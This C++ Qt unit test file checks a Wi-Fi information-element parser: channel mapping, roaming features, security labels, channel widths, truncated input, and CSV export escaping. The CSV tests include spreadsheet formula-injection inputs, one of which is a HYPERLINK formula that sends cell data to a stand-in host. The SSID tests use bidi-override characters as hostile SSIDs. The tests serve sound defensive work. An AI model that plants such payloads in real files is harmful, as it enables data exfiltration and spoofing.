// SPDX-License-Identifier: GPL-3.0-or-later
#include "ieparser.h"
#include "testhelpers.h"

#include <QTest>

class IeParserTest : public QObject
{
    Q_OBJECT
private Q_SLOTS:
    void channels_data()
    {
        QTest::addColumn<int>("freq");
        QTest::addColumn<int>("channel");
        QTest::addColumn<int>("band");
        QTest::newRow("2.4 ch1") << 2412 << 1 << int(Band::Band24);
        QTest::newRow("2.4 ch13") << 2472 << 13 << int(Band::Band24);
        QTest::newRow("2.4 ch14") << 2484 << 14 << int(Band::Band24);
        QTest::newRow("5 ch36") << 5180 << 36 << int(Band::Band5);
        QTest::newRow("5 ch165") << 5825 << 165 << int(Band::Band5);
        QTest::newRow("6 ch2") << 5935 << 2 << int(Band::Band6);
        QTest::newRow("6 ch1") << 5955 << 1 << int(Band::Band6);
        QTest::newRow("6 ch37") << 6135 << 37 << int(Band::Band6);
        QTest::newRow("6 ch233") << 7115 << 233 << int(Band::Band6);
        QTest::newRow("unknown") << 1000 << 0 << int(Band::Unknown);
    }
    void channels()
    {
        QFETCH(int, freq);
        QFETCH(int, channel);
        QFETCH(int, band);
        QCOMPARE(channelFromFrequency(freq), channel);
        QCOMPARE(int(bandFromFrequency(freq)), band);
    }

    void ssidAndRoamingFeatures()
    {
        BssInfo bss;
        bss.freqMhz = 5180;
        const QByteArray ies = ie(0, {'L', 'a', 'b'}) + rsnIe({2, 4}) + ie(54, {0x12, 0x34, 0x01}) + ie(70, {0x72, 0, 0, 0, 0}) + ie(127, {0, 0, 0x08});
        parseInformationElements(ies, bss);
        QCOMPARE(bss.ssid, QStringLiteral("Lab"));
        QVERIFY(bss.rsn);
        QCOMPARE(bss.akms, (QStringList{QStringLiteral("PSK"), QStringLiteral("FT-PSK")}));
        QVERIFY(bss.ftAkm);
        QVERIFY(bss.mdiePresent);
        QCOMPARE(bss.mobilityDomain, 0x1234);
        QVERIFY(bss.ftOverDs);
        QVERIFY(bss.ft());
        QVERIFY(bss.rrm);
        QVERIFY(bss.rrmNeighborReport);
        QVERIFY(bss.rrmBeaconReport);
        QVERIFY(bss.btm);
        QCOMPARE(bss.securityLabel(), QStringLiteral("WPA2-Personal"));
    }

    void hiddenAndHostileSsids()
    {
        // Hidden networks pad the SSID with zero bytes: that is no SSID.
        BssInfo hidden;
        parseInformationElements(ie(0, {0, 0, 0, 0}), hidden);
        QVERIFY(hidden.ssid.isEmpty());
        QVERIFY(ssidFromBytes(QByteArray(8, '\0')).isEmpty());

        // Control and bidi characters must not reach the screen or exports.
        BssInfo hostile;
        parseInformationElements(ie(0, {'a', '\n', 0xe2, 0x80, 0xae, 'b'}), hostile); // U+202E RIGHT-TO-LEFT OVERRIDE
        QCOMPARE(hostile.ssid, QStringLiteral("a\uFFFD\uFFFDb"));
        QCOMPARE(cleanSsid(QStringLiteral("x\u2028y\u0000")), QStringLiteral("x\uFFFDy\uFFFD"));
        // Ordinary and emoji SSIDs (with a zero width joiner) stay as they are.
        const QString emoji = QStringLiteral("Caf\u00e9 \U0001F468\u200D\U0001F469");
        QCOMPARE(cleanSsid(emoji), emoji);
    }

    void csvFields_data()
    {
        QTest::addColumn<QString>("value");
        QTest::addColumn<QString>("field");
        QTest::newRow("plain") << "Office" << "Office";
        QTest::newRow("empty") << "" << "";
        QTest::newRow("comma") << "a,b" << "\"a,b\"";
        QTest::newRow("quote") << "say \"hi\"" << "\"say \"\"hi\"\"\"";
        QTest::newRow("cr") << "a\rb" << "\"a\rb\"";
        QTest::newRow("formula") << "=HYPERLINK(\"http://x/?\"&A1)" << "\"'=HYPERLINK(\"\"http://x/?\"\"&A1)\"";
        QTest::newRow("plus") << "+1" << "'+1";
        QTest::newRow("minus") << "-1" << "'-1";
        QTest::newRow("at") << "@SUM(A1)" << "'@SUM(A1)";
        QTest::newRow("tab") << "\tx" << "'\tx";
        QTest::newRow("leading cr") << "\rx" << "\"'\rx\"";
        QTest::newRow("inner equals") << "a=b" << "a=b";
        // A spreadsheet that separates on ; or tab starts a cell inside the value.
        QTest::newRow("semicolon") << "a;b" << "\"a;b\"";
        QTest::newRow("formula after semicolon") << "x;=1+1;y" << "\"x;'=1+1;y\"";
        QTest::newRow("formula after semicolon and spaces") << "x; \"@SUM(A1)" << "\"x; \"\"'@SUM(A1)\"";
        QTest::newRow("formula after tab") << "x\t+1" << "x\t'+1";
        QTest::newRow("formula after line break") << "x\n-1" << "\"x\n'-1\"";
        QTest::newRow("minus inside a word") << "a;b-c" << "\"a;b-c\"";
    }
    void csvFields()
    {
        QFETCH(QString, value);
        QFETCH(QString, field);
        QCOMPARE(csvField(value), field);
    }

    void noRoamingFeatures()
    {
        BssInfo bss;
        bss.freqMhz = 2437;
        parseInformationElements(ie(0, {'x'}) + rsnIe({1}) + ie(127, {0, 0, 0}), bss);
        QVERIFY(!bss.rrm);
        QVERIFY(!bss.btm);
        QVERIFY(!bss.ft());
        QCOMPARE(bss.securityLabel(), QStringLiteral("WPA2/3-Enterprise"));
    }

    void mdieWithoutFtAkmIsNotFt()
    {
        BssInfo bss;
        parseInformationElements(rsnIe({2}) + ie(54, {0x01, 0x00, 0x00}), bss);
        QVERIFY(bss.mdiePresent);
        QVERIFY(!bss.ftAkm);
        QVERIFY(!bss.ft());
    }

    void securityLabels()
    {
        BssInfo open;
        parseInformationElements({}, open);
        QCOMPARE(open.securityLabel(), QStringLiteral("Open"));

        BssInfo wep;
        wep.privacy = true;
        parseInformationElements({}, wep);
        QCOMPARE(wep.securityLabel(), QStringLiteral("WEP"));

        BssInfo transition;
        parseInformationElements(rsnIe({2, 8}), transition);
        QCOMPARE(transition.securityLabel(), QStringLiteral("WPA2/WPA3-Personal"));

        BssInfo sae;
        parseInformationElements(rsnIe({8, 9}), sae);
        QCOMPARE(sae.securityLabel(), QStringLiteral("WPA3-Personal"));
        QVERIFY(sae.ftAkm);

        BssInfo owe;
        parseInformationElements(rsnIe({18}), owe);
        QCOMPARE(owe.securityLabel(), QStringLiteral("OWE"));

        // Label and score share one classification (review B15).
        BssInfo ftSaeExt;
        parseInformationElements(rsnIe({25}), ftSaeExt);
        QCOMPARE(ftSaeExt.akms, QStringList{QStringLiteral("FT-SAE-EXT")});
        QCOMPARE(ftSaeExt.securityLabel(), QStringLiteral("WPA3-Personal"));
        QVERIFY(ftSaeExt.securityKind().sae);

        BssInfo fils;
        parseInformationElements(rsnIe({14}), fils);
        QCOMPARE(fils.akms, QStringList{QStringLiteral("FILS-SHA256")});
        QCOMPARE(fils.securityLabel(), QStringLiteral("WPA2/3-Enterprise"));
        QVERIFY(fils.securityKind().eap);
    }

    void bssLoad()
    {
        BssInfo bss;
        parseInformationElements(ie(11, {12, 0, 255, 0, 0}), bss);
        QCOMPARE(bss.stationCount, 12);
        QCOMPARE(bss.channelUtilization, 100);
    }

    void widthsAndPhy()
    {
        BssInfo ht40;
        ht40.freqMhz = 5180;
        parseInformationElements(ie(45, {0, 0}) + ie(61, {36, 0x05, 0, 0, 0}), ht40);
        QCOMPARE(ht40.widthMhz, 40);
        QCOMPARE(ht40.phy, QStringLiteral("n"));

        BssInfo vht80;
        vht80.freqMhz = 5180;
        parseInformationElements(ie(191, {0}) + ie(192, {1, 42, 0}), vht80);
        QCOMPARE(vht80.widthMhz, 80);
        QCOMPARE(vht80.phy, QStringLiteral("ac"));

        BssInfo vht160;
        parseInformationElements(ie(192, {1, 42, 50}), vht160);
        QCOMPARE(vht160.widthMhz, 160);

        // HE operation with 6 GHz Operation Information present (params bit 17), 160 MHz.
        BssInfo he6;
        he6.freqMhz = 6135;
        parseInformationElements(ie(255, {35, 0}) + ie(255, {36, 0x00, 0x00, 0x02, 0x00, 0xfc, 0xff, 37, 0x03, 39, 47, 0}), he6);
        QCOMPARE(he6.widthMhz, 160);
        QCOMPARE(he6.phy, QStringLiteral("ax"));

        // EHT Operation, 320 MHz in 6 GHz: primary channel 37 in the 320 MHz
        // channel around 31 (CCFS1); CCFS0 is the primary 160 MHz centre.
        BssInfo eht320;
        eht320.freqMhz = 6135;
        parseInformationElements(ie(255, {35, 0}) + ie(255, {108, 0}) + ie(255, {106, 0x01, 0, 0, 0, 0, 0x04, 47, 31}), eht320);
        QCOMPARE(eht320.widthMhz, 320);
        QCOMPARE(eht320.centerFreqMhz, 6105);
        QCOMPARE(eht320.phy, QStringLiteral("be"));
        // Without operation information the element says nothing about the width.
        BssInfo ehtNoInfo;
        ehtNoInfo.freqMhz = 6135;
        parseInformationElements(ie(255, {106, 0x00, 0, 0, 0, 0, 0x04, 47, 31}), ehtNoInfo);
        QCOMPARE(ehtNoInfo.widthMhz, 20);
        // Truncated: ignored.
        BssInfo ehtShort;
        ehtShort.freqMhz = 6135;
        parseInformationElements(ie(255, {106, 0x01, 0, 0, 0, 0, 0x04}), ehtShort);
        QCOMPARE(ehtShort.widthMhz, 20);

        BssInfo eht;
        parseInformationElements(ie(255, {35}) + ie(255, {108}), eht);
        QCOMPARE(eht.phy, QStringLiteral("be"));

        BssInfo legacy;
        legacy.freqMhz = 2412;
        parseInformationElements({}, legacy);
        QCOMPARE(legacy.phy, QStringLiteral("b/g"));
    }

    void truncatedInputStopsCleanly()
    {
        BssInfo bss;
        QByteArray ies = ie(0, {'a', 'b'});
        ies.append(char(48));
        ies.append(char(40)); // claims 40 bytes, none follow
        parseInformationElements(ies, bss);
        QCOMPARE(bss.ssid, QStringLiteral("ab"));
        QVERIFY(!bss.rsn);
    }

    void truncatedRsnBody()
    {
        BssInfo bss;
        // AKM count says 5 but only one suite present.
        parseInformationElements(ie(48, {1, 0, 0, 0x0f, 0xac, 4, 1, 0, 0, 0x0f, 0xac, 4, 5, 0, 0, 0x0f, 0xac, 2}), bss);
        QCOMPARE(bss.akms, QStringList{QStringLiteral("PSK")});
    }

    void wpa1VendorElement()
    {
        BssInfo bss;
        parseInformationElements(ie(221, {0x00, 0x50, 0xf2, 0x01, 1, 0, 0x00, 0x50, 0xf2, 2, 1, 0, 0x00, 0x50, 0xf2, 2, 1, 0, 0x00, 0x50, 0xf2, 2}), bss);
        QVERIFY(bss.wpa1);
        QVERIFY(!bss.rsn);
        // WPA1 uses the 00-50-F2 OUI for its AKM suites (review N7).
        QCOMPARE(bss.akms, QStringList{QStringLiteral("PSK")});
        QCOMPARE(bss.securityLabel(), QStringLiteral("WPA-Personal"));
        BssInfo eap;
        parseInformationElements(ie(221, {0x00, 0x50, 0xf2, 0x01, 1, 0, 0x00, 0x50, 0xf2, 2, 1, 0, 0x00, 0x50, 0xf2, 2, 1, 0, 0x00, 0x50, 0xf2, 1}), eap);
        QCOMPARE(eap.securityLabel(), QStringLiteral("WPA-Enterprise"));
    }

    void sha384AkmsAndDefault()
    {
        BssInfo ftSha384;
        ftSha384.mdiePresent = true;
        parseInformationElements(rsnIe({19}), ftSha384);
        QCOMPARE(ftSha384.akms, QStringList{QStringLiteral("FT-PSK-SHA384")});
        QVERIFY(ftSha384.ftAkm);
        QVERIFY(ftSha384.securityKind().psk);
        BssInfo pskSha384;
        parseInformationElements(rsnIe({20}), pskSha384);
        QCOMPARE(pskSha384.securityLabel(), QStringLiteral("WPA2-Personal"));
        // An RSN element that stops after the group cipher: 802.1X by default.
        BssInfo truncated;
        parseInformationElements(ie(48, {1, 0, 0x00, 0x0f, 0xac, 4}), truncated);
        QCOMPARE(truncated.akms, QStringList{QStringLiteral("802.1X")});
    }

    void eightyPlusEightyIsNotContiguous()
    {
        // VHT, new signalling: CCFS0 42 (36-48), CCFS1 155 (149-161): 80+80.
        BssInfo vht8080;
        vht8080.freqMhz = 5180;
        parseInformationElements(ie(191, {0}) + ie(192, {1, 42, 155}), vht8080);
        QCOMPARE(vht8080.widthMhz, 80);
        QCOMPARE(vht8080.centerFreqMhz, 5210);
        // CCFS1 8 channels from CCFS0: contiguous 160 MHz around CCFS1.
        BssInfo vht160;
        vht160.freqMhz = 5180;
        parseInformationElements(ie(191, {0}) + ie(192, {1, 42, 50}), vht160);
        QCOMPARE(vht160.widthMhz, 160);
        QCOMPARE(vht160.centerFreqMhz, 5250);
        // 6 GHz: control 3 with segments far apart.
        BssInfo he8080;
        he8080.freqMhz = 6135;
        parseInformationElements(ie(255, {35, 0}) + ie(255, {36, 0x00, 0x00, 0x02, 0x00, 0xfc, 0xff, 37, 0x03, 39, 111, 0}), he8080);
        QCOMPARE(he8080.widthMhz, 80);
    }
};

QTEST_GUILESS_MAIN(IeParserTest)
#include "ieparsertest.moc"
